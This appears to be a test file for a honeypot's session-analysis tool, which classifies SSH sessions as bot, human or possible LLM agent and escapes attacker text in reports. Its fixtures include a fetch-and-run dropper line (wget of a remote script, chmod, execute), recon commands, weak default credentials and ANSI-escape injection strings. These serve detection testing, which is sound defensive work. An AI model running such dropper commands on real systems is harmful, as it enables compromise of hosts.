"""Offline analysis (docs/SPEC.md §7, M4): features from logs, rules R1-R4, the report.

Rule tests use synthetic features; session tests use synthetic event logs in
mirage's and Cowrie's formats. No honeypot runs here (see test_bot_sim.py).
"""

from __future__ import annotations

import dataclasses
import gzip
import json
import time
from datetime import UTC, datetime
from pathlib import Path

import pytest
from typer.testing import CliRunner

from mirage.analysis import classifier as c
from mirage.analysis.features import (
    Features,
    Session,
    build_sessions,
    extract,
    read_events,
    split_commands,
)
from mirage.analysis.report import dumps, list_rows, render_list, render_text, to_dict
from mirage.cli import app
from mirage.config import AnalysisConfig

T0 = 1_797_150_000.0
CFG = AnalysisConfig()
RECON = "uname -a; nproc; cat /proc/cpuinfo | grep name | head -n 1"
PAYLOAD = "cd /tmp || cd /var/tmp; wget -q http://203.0.113.50/x.sh -O .x; chmod +x .x; ./.x"


def iso(t: float) -> str:
    return datetime.fromtimestamp(T0 + t, UTC).isoformat().replace("+00:00", "Z")


def ev(eventid: str, t: float, session: str = "s1", **fields) -> dict:
    return {
        "eventid": eventid,
        "timestamp": iso(t),
        "session": session,
        "src_ip": "198.51.100.7",
        "src_port": 40000,
        "dst_ip": "203.0.113.10",
        "dst_port": 2222,
        "sensor": "test",
        **fields,
    }


def write_log(path: Path, events: list[dict]) -> Path:
    path.write_text("".join(json.dumps(e) + "\n" for e in events), encoding="utf-8")
    return path


def session_of(events: list[dict]) -> Session:
    (session,) = build_sessions(events).values()
    return session


def line(t: float, ch: int, text: str, latency_ms: int, *, session="s1", route="handler",
         status=0, out=10, pasted=False) -> list[dict]:  # fmt: skip
    """A command line as mirage logs it: input and output once it ran."""
    done = t + latency_ms / 1000
    return [
        ev("cowrie.command.input", done, session, channel_id=ch, input=text, route=route,
           pasted=pasted),
        ev("mirage.command.output", done, session, channel_id=ch, input=text, output_len=out,
           latency_ms=latency_ms, route=route, exit_status=status),
    ]  # fmt: skip


def typed(t: float, ch: int, text: str, deltas_ms: list[int], **extra) -> tuple[list[dict], float]:
    """Keystrokes, one raw event per key (len 1), at the given gaps. Returns the end time."""
    events = []
    for i, _ in enumerate(text + "\r"):
        delta = deltas_ms[i % len(deltas_ms)]
        t += delta / 1000
        fields = {"len": 1, "backspaces": 0, "tabs": 0, "arrows": 0, "controls": 0,
                  "paste": False, "ts_delta_ms": delta}  # fmt: skip
        if i == 0:
            fields.update(extra)
        events.append(ev("mirage.input.raw", t, channel_id=ch, **fields))
    return events, t


def bot_events(session: str = "s1") -> list[dict]:
    return [
        ev("cowrie.session.connect", 0, session, protocol="ssh"),
        ev("cowrie.client.version", 0.01, session, version="SSH-2.0-paramiko_5.1.0"),
        ev("cowrie.login.failed", 0.05, session, username="root", password="admin"),
        ev("cowrie.login.success", 0.1, session, username="root", password="123456"),
        ev("mirage.channel.open", 0.15, session, channel_id=0, channel_type="exec",
           pty_requested=False, term_type=None, term_size=None, command=RECON),
        *line(0.16, 0, RECON, 30, session=session),
        ev("mirage.channel.open", 0.25, session, channel_id=1, channel_type="exec",
           pty_requested=False, term_type=None, term_size=None, command=PAYLOAD),
        *line(0.26, 1, PAYLOAD, 20, session=session, route="static"),
        ev("cowrie.session.file_download", 0.27, session, channel_id=1,
           url="http://203.0.113.50/x.sh", outfile="/tmp/.x"),
        ev("cowrie.session.closed", 0.5, session, duration=0.5),
    ]  # fmt: skip


def human_events() -> list[dict]:
    events = [
        ev("cowrie.session.connect", 0, protocol="ssh"),
        ev("cowrie.client.version", 0.01, version="SSH-2.0-OpenSSH_10.0p2 Debian-5"),
        ev("cowrie.login.success", 2.0, username="root", password="123456"),
        ev("mirage.channel.open", 2.1, channel_id=0, channel_type="shell", pty_requested=True,
           term_type="xterm-256color", term_size=[120, 40], command=None),
    ]  # fmt: skip
    t = 4.0
    script = [
        ("ls", [180, 95, 240], {}),
        ("cd www2", [150, 310, 90, 200], {"backspaces": 1}),
        ("ls -la", [130, 170, 260, 80], {"tabs": 1}),
        ("cat config.php", [110, 220, 140, 330, 90], {}),
        ("sl", [160, 120], {}),
        ("ls", [200, 140], {}),
    ]
    thinks = [3.0, 7.5, 2.2, 11.0, 4.0, 2.6]
    for (text, deltas, extra), think in zip(script, thinks, strict=True):
        t += think
        keys, t = typed(t, 0, text, deltas, **extra)
        events += keys
        not_found = text == "sl"
        events += line(t, 0, text, 15, route="not_found" if not_found else "vfs",
                       status=127 if not_found else 0)  # fmt: skip
        t += 0.015
    events.append(ev("cowrie.client.size", t + 1, channel_id=0, width=100, height=30))
    events.append(ev("cowrie.session.closed", t + 5, duration=t + 5))
    return events


def auth_only_events() -> list[dict]:
    events = [ev("cowrie.session.connect", 0, protocol="ssh"),
              ev("cowrie.client.version", 0.01, version="SSH-2.0-Go")]  # fmt: skip
    for i, (user, pw) in enumerate([("root", "root"), ("admin", "admin"), ("ubnt", "ubnt")]):
        events.append(ev("cowrie.login.failed", 3.1 * (i + 1), username=user, password=pw))
    events.append(ev("cowrie.session.closed", 12, duration=12.0))
    return events


def features(**overrides) -> Features:
    base = Features(
        commands=0, gaps=(), first_delay=None, exec_channels=0, shell_channels=0,
        pty_channels=0, exec_only=False, first_line_commands=0, keystroke_data=False,
        typed_chars=0, bulk_chars=0, small_chars=0, paste_chunks=0, pasted_lines=0,
        backspaces=0, tabs=0, arrows=0, resizes=0, key_delta_cv=None, exploration=(),
        retries=(), auth_only=False, forwarding=False, injection=False,
    )  # fmt: skip
    return dataclasses.replace(base, **overrides)


MIRAGE = Session("m", source="mirage")
COWRIE = Session("c", source="cowrie")


# --- R1 timing -----------------------------------------------------------------------------


def test_r1_fast_lines_are_bot():
    result = c.r1_timing(features(commands=4, gaps=(0.1, 0.2, 0.05)), CFG)
    assert result.verdict == c.BOT and "0.10 s" in result.reason


def test_r1_needs_two_lines_a_single_exec_counts_in_r4_only():
    # one piece of evidence, one vote: exec without a PTY is R4's (review finding)
    assert c.r1_timing(features(commands=1, exec_only=True), CFG).verdict == c.NA
    assert c.r1_timing(features(commands=1), CFG).verdict == c.NA
    assert c.r1_timing(features(), CFG).verdict == c.NA


def test_r1_slow_and_variable_is_human():
    result = c.r1_timing(features(commands=4, gaps=(2.0, 9.0, 4.0)), CFG)
    assert result.verdict == c.HUMAN and "variable" in result.reason


def test_r1_slow_but_regular_or_one_gap_is_na():
    regular = c.r1_timing(features(commands=4, gaps=(3.0, 3.1, 2.9)), CFG)
    assert regular.verdict == c.NA and "regular" in regular.reason
    assert c.r1_timing(features(commands=2, gaps=(5.0,)), CFG).verdict == c.NA


def test_r1_between_thresholds_is_na():
    assert c.r1_timing(features(commands=3, gaps=(1.6, 1.8)), CFG).verdict == c.NA


def test_r1_defaults_follow_the_cyberlab_calibration():
    # bots opening one exec channel per command: 0.5-1.5 s round trips (docs/SPEC.md 7)
    assert c.r1_timing(features(commands=19, gaps=(0.9, 1.2, 1.1)), CFG).verdict == c.BOT


# --- R2 keystrokes -------------------------------------------------------------------------


def test_r2_needs_keystroke_data():
    assert "Cowrie" in c.r2_keystrokes(features(), COWRIE, CFG).reason
    assert "no PTY" in c.r2_keystrokes(features(), MIRAGE, CFG).reason


def test_r2_whole_lines_without_corrections_are_bot():
    f = features(keystroke_data=True, typed_chars=120, bulk_chars=110, small_chars=10)
    assert c.r2_keystrokes(f, MIRAGE, CFG).verdict == c.BOT


def test_r2_whole_lines_with_corrections_are_not_bot():
    f = features(keystroke_data=True, typed_chars=120, bulk_chars=110, backspaces=2)
    assert c.r2_keystrokes(f, MIRAGE, CFG).verdict == c.NA


def test_r2_key_by_key_with_corrections_tab_resize_is_human():
    f = features(keystroke_data=True, typed_chars=80, small_chars=80, backspaces=1, tabs=2,
                 resizes=1)  # fmt: skip
    result = c.r2_keystrokes(f, MIRAGE, CFG)
    assert result.verdict == c.HUMAN
    assert "backspace" in result.reason and "Tab" in result.reason and "resize" in result.reason


def test_r2_key_by_key_with_variable_timing_is_human():
    f = features(keystroke_data=True, typed_chars=80, small_chars=80, key_delta_cv=0.6)
    assert c.r2_keystrokes(f, MIRAGE, CFG).verdict == c.HUMAN


def test_r2_key_by_key_but_metronomic_is_na():
    f = features(keystroke_data=True, typed_chars=80, small_chars=80, key_delta_cv=0.05)
    assert c.r2_keystrokes(f, MIRAGE, CFG).verdict == c.NA


def test_r2_bracketed_paste_alone_is_not_a_bot_signal():
    f = features(keystroke_data=True, typed_chars=3, paste_chunks=2, pasted_lines=2)
    result = c.r2_keystrokes(f, MIRAGE, CFG)
    assert result.verdict == c.NA and "paste" in result.reason


# --- R3 client -----------------------------------------------------------------------------


@pytest.mark.parametrize(
    "banner",
    ["SSH-2.0-libssh_0.9.6", "SSH-2.0-libssh2_1.10.0", "SSH-2.0-paramiko_3.4.0", "SSH-2.0-Go",
     "SSH-2.0-AsyncSSH_2.17.0", "SSH-2.0-JSCH-0.1.54", "SSH-2.0-Renci.SshNet.SshClient.0.0.1"],
)  # fmt: skip
def test_r3_library_banners_are_bot(banner):
    session = Session("x", client_version=banner)
    assert c.r3_client(session, CFG).verdict == c.BOT


@pytest.mark.parametrize(
    "banner", ["SSH-2.0-OpenSSH_9.6p1 Ubuntu-3", "SSH-2.0-PuTTY_Release_0.81", None]
)
def test_r3_interactive_clients_are_na(banner):
    assert c.r3_client(Session("x", client_version=banner), CFG).verdict == c.NA


# --- R4 behaviour --------------------------------------------------------------------------


def test_r4_payload_chain_right_after_login_is_bot():
    f = features(commands=1, first_line_commands=5, first_delay=0.2)
    assert c.r4_behaviour(f, CFG).verdict == c.BOT


def test_r4_chain_long_after_login_is_not_a_payload():
    f = features(commands=1, first_line_commands=5, first_delay=60.0)
    assert c.r4_behaviour(f, CFG).verdict == c.NA


def test_r4_exec_without_pty_is_bot():
    assert c.r4_behaviour(features(commands=2, exec_only=True), CFG).verdict == c.BOT


def test_r4_output_driven_steps_are_human():
    f = features(commands=4, exploration=("cat config.php",), retries=("sl -> ls",))
    result = c.r4_behaviour(f, CFG)
    assert result.verdict == c.HUMAN and "config.php" in result.reason


def test_r4_payload_and_exploration_is_mixed():
    f = features(commands=3, first_line_commands=4, first_delay=0.1, exploration=("cd x",))
    assert c.r4_behaviour(f, CFG).verdict == c.NA


# --- decision, flags -----------------------------------------------------------------------


def test_fewer_than_two_applicable_rules_is_unknown():
    exec_only = c.decide(features(commands=1, exec_only=True), Session("x"), CFG)
    assert exec_only.label == c.UNKNOWN  # R4 alone: `ssh host uptime` may be a human
    lone = c.decide(features(commands=1), Session("x", client_version="SSH-2.0-Go"), CFG)
    assert lone.label == c.UNKNOWN and "only 1" in lone.reason


def test_tie_is_unknown():
    f = features(commands=4, gaps=(3.0, 8.0, 2.0), exec_only=False)
    session = Session("x", client_version="SSH-2.0-paramiko_3.4.0")
    verdict = c.decide(f, session, CFG)  # R1 human, R3 bot
    assert verdict.label == c.UNKNOWN and "tie" in verdict.reason


def test_weights_come_from_config():
    f = features(commands=4, gaps=(3.0, 8.0, 2.0))
    session = Session("x", client_version="SSH-2.0-paramiko_3.4.0")
    cfg = AnalysisConfig(weights={"R1": 2.0, "R2": 1.0, "R3": 1.0, "R4": 1.0})
    assert c.decide(f, session, cfg).label == c.HUMAN


def test_auth_only_is_unknown_with_flag():
    verdict = c.decide(features(auth_only=True), Session("x", login_attempts=3), CFG)
    assert verdict.label == c.UNKNOWN and verdict.flags == ("auth_only",)


def test_llm_agent_candidate_r4_human_and_r2_bot():
    f = features(commands=5, gaps=(4.0, 4.2, 3.9, 4.1), keystroke_data=True, typed_chars=200,
                 bulk_chars=200, exploration=("cat notes.txt",))  # fmt: skip
    verdict = c.decide(f, MIRAGE, CFG)
    assert verdict.rule("R2").verdict == c.BOT and verdict.rule("R4").verdict == c.HUMAN
    assert "llm_agent_candidate" in verdict.flags


def test_llm_agent_candidate_library_client_at_model_pace():
    f = features(commands=4, gaps=(5.0, 6.0, 5.5), exploration=("cd backup2",))
    session = Session("x", client_version="SSH-2.0-paramiko_3.4.0")
    assert "llm_agent_candidate" in c.decide(f, session, CFG).flags
    fast = dataclasses.replace(f, gaps=(0.1, 0.1, 0.1))  # a script, not a model
    assert "llm_agent_candidate" not in c.decide(fast, session, CFG).flags


def test_forwarding_and_injection_flags():
    verdict = c.decide(features(forwarding=True, injection=True), Session("x"), CFG)
    assert {"forwarding_attempt", "injection_attempt"} <= set(verdict.flags)


def test_config_rejects_unknown_rules_and_bad_thresholds():
    with pytest.raises(ValueError):
        AnalysisConfig(weights={"R9": 1.0})
    with pytest.raises(ValueError):
        AnalysisConfig(r1_bot_median_seconds=3, r1_human_median_seconds=1)


# --- sessions from mirage logs -------------------------------------------------------------


def test_bot_session_is_bot_with_r1_r3_r4():
    session = session_of(bot_events())
    verdict = c.classify(session)
    assert verdict.label == c.BOT
    for rule in ("R1", "R3", "R4"):
        assert verdict.rule(rule).verdict == c.BOT, verdict.rule(rule)
    assert verdict.rule("R2").verdict == c.NA
    assert "paramiko" in verdict.rule("R3").reason
    assert "chains 5 commands" in verdict.rule("R4").reason


def test_human_session_is_human():
    session = session_of(human_events())
    f = extract(session)
    assert f.keystroke_data and f.backspaces == 1 and f.tabs == 1 and f.resizes == 1
    assert "cat config.php" in f.exploration and "sl -> ls" in f.retries
    verdict = c.classify(session)
    assert verdict.label == c.HUMAN, verdict
    assert verdict.rule("R1").verdict == c.HUMAN
    assert verdict.rule("R2").verdict == c.HUMAN
    assert verdict.rule("R4").verdict == c.HUMAN
    assert verdict.flags == ()


def test_auth_only_session():
    session = session_of(auth_only_events())
    verdict = c.classify(session)
    assert (verdict.label, verdict.flags) == (c.UNKNOWN, ("auth_only",))
    text = render_text(session)
    assert "Login attempts (3)" in text and "ubnt / ubnt" in text and "/s)" in text


def test_shell_opened_without_commands_is_not_auth_only():
    events = [
        ev("cowrie.session.connect", 0, protocol="ssh"),
        ev("cowrie.login.success", 1, username="root", password="x"),
        ev("mirage.channel.open", 1.1, channel_id=0, channel_type="shell", pty_requested=True),
        ev("cowrie.session.closed", 9, duration=9.0),
    ]
    assert "auth_only" not in c.classify(session_of(events)).flags


def test_submission_time_comes_from_the_output_latency():
    # an LLM answer took 9 s: the think time before the next line excludes it
    events = [
        ev("cowrie.login.success", 0, username="root", password="x"),
        *line(1.0, 0, "apt list --upgradable", 9000),
        *line(10.3, 0, "id", 5),
    ]
    f = extract(session_of(events))
    assert f.gaps == pytest.approx((0.3,), abs=0.01)


def test_channels_of_one_connection_stay_apart():
    session = session_of(bot_events())
    assert set(session.channels) == {0, 1}
    assert [cmd.channel for cmd in session.commands] == [0, 1]
    assert session.downloads == [("http://203.0.113.50/x.sh", "/tmp/.x")]


def test_sessions_are_grouped_by_id(tmp_path):
    log = write_log(tmp_path / "m.json", bot_events("aaa111") + auth_only_events())
    sessions = build_sessions(read_events(log))
    assert set(sessions) == {"aaa111", "s1"}
    assert set(build_sessions(read_events(log), prefix="aaa")) == {"aaa111"}


def test_split_commands_respects_quotes():
    assert split_commands("echo 'a;b' && ls | wc -l; id &") == ["echo 'a;b'", "ls", "wc -l", "id"]
    assert len(split_commands(PAYLOAD)) == 5


# --- reading untrusted logs ----------------------------------------------------------------


def test_malformed_and_oversized_lines_are_skipped(tmp_path, monkeypatch):
    from mirage.analysis import features as feat

    monkeypatch.setattr(feat, "MAX_LINE_CHARS", 200)
    good = json.dumps(ev("cowrie.session.connect", 0))
    log = tmp_path / "bad.json"
    log.write_text(
        'not json\n[1, 2]\n{"eventid": 5, "session": "x"}\n'
        + '{"eventid": "cowrie.command.input", "session": "s1", "input": "'
        + "A" * 500
        + '"}\n'
        + good
        + "\n"
        + good,  # last line without newline
        encoding="utf-8",
    )
    assert [e["eventid"] for e in read_events(log)] == ["cowrie.session.connect"] * 2


def test_bad_field_types_do_not_crash():
    events = [
        ev("cowrie.session.connect", 0, src_port="x", dst_port=None),
        ev("cowrie.login.success", 1, username=["a"], password={"b": 1}),
        ev("mirage.input.raw", 2, channel_id="zero", len="NaN", ts_delta_ms=True),
        ev("cowrie.command.input", 3, input=None, channel_id=1.5),
        {"eventid": "cowrie.session.closed", "session": "s1", "timestamp": "yesterday"},
    ]
    session = session_of(events)
    assert c.classify(session).label == c.UNKNOWN
    render_text(session)


def test_gzip_logs_are_read(tmp_path):
    log = tmp_path / "m.json.gz"
    with gzip.open(log, "wt", encoding="utf-8") as fh:
        fh.writelines(json.dumps(e) + "\n" for e in bot_events())
    assert c.classify(session_of(list(read_events(log)))).label == c.BOT


# --- Cowrie logs ---------------------------------------------------------------------------


def cowrie_events() -> list[dict]:
    """Cowrie's own shape: no channel ids, no routes, no keystrokes."""
    return [
        ev("cowrie.session.connect", 0, protocol="ssh", message="New connection"),
        ev("cowrie.client.version", 0.1, version="SSH-2.0-libssh_0.9.6"),
        ev("cowrie.login.success", 0.3, username="root", password="1234"),
        ev("cowrie.command.input", 0.5, input=PAYLOAD, message=f"CMD: {PAYLOAD}"),
        ev("cowrie.session.closed", 2.0, duration="1.7"),
    ]


def test_cowrie_session_is_read_and_classified():
    session = session_of(cowrie_events())
    assert session.source == "cowrie" and session.duration == pytest.approx(1.7)
    verdict = c.classify(session)
    assert verdict.rule("R2").verdict == c.NA and "Cowrie" in verdict.rule("R2").reason
    assert verdict.label == c.BOT  # R3 libssh, R4 payload chain right after login


# --- the report ----------------------------------------------------------------------------

ANSI = "\x1b[31mred\x1b]0;owned\x07"


def ansi_events() -> list[dict]:
    return [
        ev("cowrie.session.connect", 0, protocol="ssh"),
        ev("cowrie.client.version", 0.01, version="SSH-2.0-" + ANSI),
        ev("cowrie.login.success", 0.1, username="ro\x1bot", password="p\x1b[2Jw"),
        *line(0.5, 0, "echo " + ANSI, 3),
        ev("cowrie.session.file_download", 0.6, channel_id=0, url="http://x/\x1b[1m", outfile=""),
        ev("mirage.injection.suspected", 0.6, channel_id=0, input="ignore\x1b[8m", pattern="p"),
    ]


def test_report_escapes_attacker_text():
    text = render_text(session_of(ansi_events()))
    assert "\x1b" not in text and "\x07" not in text
    assert "\\x1b[31mred" in text and "\\x07" in text


def test_json_report_is_terminal_safe_and_complete():
    data = to_dict(session_of(bot_events()))
    assert data["classification"]["label"] == "bot"
    verdicts = [r["verdict"] for r in data["classification"]["rules"]]
    assert verdicts == ["bot", "n/a", "bot", "bot", "n/a"]  # R5: no trap information
    out = dumps(to_dict(session_of(ansi_events())))
    assert "\x1b" not in out and "\\u001b[31mred" in out


# --- CLI -----------------------------------------------------------------------------------

runner = CliRunner()


@pytest.fixture
def log(tmp_path):
    return write_log(
        tmp_path / "mirage.json",
        bot_events("b0b0b0b0b0b0") + human_events() + ansi_events_for("e5c5e5c5e5c5"),
    )


def ansi_events_for(session: str) -> list[dict]:
    return [{**e, "session": session} for e in ansi_events()]


def invoke(*args: str):
    return runner.invoke(app, ["report", *args, "--config", "missing-config.yaml"])


def test_cli_report_session(log):
    result = invoke("b0b0b0b0b0b0", "--log", str(log))
    assert result.exit_code == 0, result.output
    assert "Verdict: BOT" in result.output and "R3 client" in result.output


def test_cli_report_prefix_json_and_list(log):
    result = invoke("b0b0", "--log", str(log), "--json")
    assert result.exit_code == 0 and json.loads(result.output)["session"] == "b0b0b0b0b0b0"
    listing = invoke("--list", "--log", str(log))
    assert listing.exit_code == 0
    assert "b0b0b0b0b0b0" in listing.output and "human" in listing.output
    rows = json.loads(invoke("--list", "--json", "--log", str(log)).output)
    assert {r["label"] for r in rows} >= {"bot", "human"}


def test_cli_report_escapes_and_errors(log):
    result = invoke("e5c5", "--log", str(log))
    assert result.exit_code == 0 and "\x1b" not in result.output
    missing = invoke("\x1b[31mnope", "--log", str(log))
    assert missing.exit_code == 1 and "\x1b" not in missing.output
    assert invoke("--log", str(log)).exit_code == 2  # neither an id nor --list
    assert invoke("--list", "--log", str(log.parent / "none.json")).exit_code == 2


@pytest.mark.parametrize(
    ("banner", "reason"),
    [
        ("SSH-2.0-PUTTY", "posing"),
        ("GET / HTTP/1.1", "probe"),
        ("SSH-2.0-Granados-1.0", "Granados"),
    ],
)
def test_r3_bot_banners_and_probes(banner, reason):
    result = c.r3_client(Session("x", client_version=banner), CFG)
    assert result.verdict == c.BOT and reason in result.reason


# --- Cowrie fixture and CyberLab format -----------------------------------------------------

COWRIE_SAMPLE = Path(__file__).parent / "data" / "cowrie_sample.json"
CYBERLAB_SAMPLE = Path(__file__).parent / "data" / "cyberlab_sample.json"


def test_cowrie_fixture_sessions():
    sessions = build_sessions(read_events(COWRIE_SAMPLE))
    bot, human, auth = sessions["a1b2c3d4e5f6"], sessions["0f9e8d7c6b5a"], sessions["5e6f7a8b9c0d"]
    assert bot.client_version == "SSH-2.0-libssh_0.9.6"  # Cowrie <= 2.2 logs b'...'
    assert bot.hassh and bot.downloads and bot.commands[0].failed  # ./x.sh not found
    verdict = c.classify(bot)
    assert verdict.label == c.BOT
    # one chained line: no gap for R1; the library client and the payload decide
    assert [verdict.rule(r).verdict for r in ("R1", "R3", "R4")] == [c.NA, c.BOT, c.BOT]
    human_verdict = c.classify(human)
    assert human.channels[None].pty  # cowrie.client.size = the PTY request
    assert human_verdict.label == c.HUMAN, human_verdict
    assert "sl -> ls" in human_verdict.rule("R4").reason
    assert (c.classify(auth).label, c.classify(auth).flags) == (c.UNKNOWN, ("auth_only",))
    text = render_text(human)
    assert "\x1b" not in text and "\\x1b[31mhello" in text


def test_cyberlab_session_per_line_format():
    sessions = build_sessions(read_events(CYBERLAB_SAMPLE))
    session = sessions["c0ffee000001"]
    assert session.client_version == "SSH-2.0-libssh-0.6.3"
    assert session.src_ip == "f0bb" + "0" * 60  # pseudonymised
    inputs = [cmd.input for cmd in session.commands]
    assert inputs[:2] == ["uname -a", "cat /proc/cpuinfo | grep name | wc -l"]
    assert c.classify(session).label == c.BOT
    assert c.classify(sessions["c0ffee000002"]).flags == ("auth_only",)


def test_cli_reads_the_cowrie_fixture():
    result = invoke("0f9e8d", "--log", str(COWRIE_SAMPLE))
    assert result.exit_code == 0 and "Verdict: HUMAN" in result.output
    assert "cowrie log" in result.output and "\x1b" not in result.output


def test_a_rule_weighted_zero_casts_no_vote():
    cfg = AnalysisConfig(weights={"R1": 0.0, "R2": 1.0, "R3": 1.0, "R4": 1.0})
    f = features(commands=4, gaps=(0.1, 0.1, 0.1))
    verdict = c.decide(f, Session("x", client_version="SSH-2.0-Go"), cfg)
    assert verdict.label == c.UNKNOWN and "only 1" in verdict.reason


@pytest.mark.parametrize("weight", [float("nan"), float("inf"), -1.0])
def test_weights_must_be_finite_and_not_negative(weight):
    with pytest.raises(ValueError, match="weights"):
        AnalysisConfig(weights={"R1": weight})


# --- hostile logs (review findings) ---------------------------------------------------------


def _jsonl(tmp_path, *events, raw: str = ""):
    path = tmp_path / "hostile.json"
    lines = [json.dumps(e) for e in events]
    path.write_text("\n".join(lines) + "\n" + raw, encoding="utf-8")
    return path


def _event(eventid, ts="2026-12-10T20:00:00Z", **fields):
    return {"eventid": eventid, "session": "s1", "timestamp": ts, **fields}


def test_hostile_channel_type_and_times_do_not_reach_the_terminal(tmp_path):
    path = _jsonl(
        tmp_path,
        _event("mirage.session.connect", src_ip="203.0.113.9"),
        _event("mirage.channel.open", channel_id=0, channel_type="\x1b]0;PWN\x07\x1b[2J"),
        _event("mirage.command.input", channel_id=0, input="id"),
        _event("mirage.command.output", channel_id=0, input="id", latency_ms=2 * 10**12),
        _event("mirage.command.input", ts="1960-01-01T00:00:00Z", channel_id=0, input="ls"),
        _event("mirage.command.input", ts="9999-12-31T23:59:59-14:00", channel_id=0, input="ls"),
        _event("mirage.command.output", channel_id=0, input="ls", latency_ms=10**400),
        raw="[" * 100_000 + "]" * 100_000 + "\n",  # RecursionError in json
    )
    sessions = build_sessions(read_events(path))
    session = sessions["s1"]
    assert all(cmd.ts >= 0 for cmd in session.commands)
    text = render_text(session) + render_list(list_rows([session]))
    assert "\x1b" not in text and "\x07" not in text
    assert dumps(to_dict(session))


def test_exploration_and_retries_stay_fast_on_hostile_lines(tmp_path):
    names = " ".join(f"q{i} q{i}" for i in range(400))
    events = [_event("cowrie.command.input", input="ls")]
    events += [_event("cowrie.command.input", input=f"cat {names}")] * 300
    long = "a" * 3000
    events += [_event("cowrie.command.input", input=n) for n in (long, long + "b") * 50]
    events += [_event("cowrie.command.failed", input=long)]
    session = build_sessions(read_events(_jsonl(tmp_path, *events)))["s1"]
    start = time.process_time()
    c.classify(session)
    assert time.process_time() - start < 5


def test_cli_reports_a_broken_gzip(tmp_path):
    path = tmp_path / "broken.json.gz"
    path.write_bytes(b"\x1f\x8b\x08\x00garbage\x1b[2J")
    result = invoke("--list", "--log", str(path))
    assert result.exit_code == 2 and "cannot read" in result.output
    assert "\x1b" not in result.output


def test_cli_empty_session_id_is_no_id():
    result = invoke("", "--log", str(COWRIE_SAMPLE))
    assert result.exit_code == 2


def test_a_url_that_may_be_the_llms_is_flagged_not_hidden(tmp_path):
    base = {"session": "s1", "timestamp": "2026-12-24T10:00:00.000000Z", "src_ip": "192.0.2.1"}
    url, sha = "http://mixed.example/x.sh", "ab" * 32
    path = _jsonl(
        tmp_path,
        {**base, "eventid": "cowrie.session.file_download", "url": url, "source": "llm"},
        {**base, "eventid": "mirage.ioc.decoded", "encoding": "base64", "decoded": "id",
         "sha256": sha, "source": "llm"},
        {**base, "eventid": "cowrie.session.file_download", "url": "http://plain.example/y"},
    )  # fmt: skip
    session = build_sessions(read_events(path))["s1"]
    assert [u for u, _ in session.downloads] == [url, "http://plain.example/y"]
    assert [d[2] for d in session.decoded] == [sha]
    assert session.from_model == [url, sha]
    text = render_text(session, AnalysisConfig())
    assert text.count("[may be the LLM's own text]") == 2
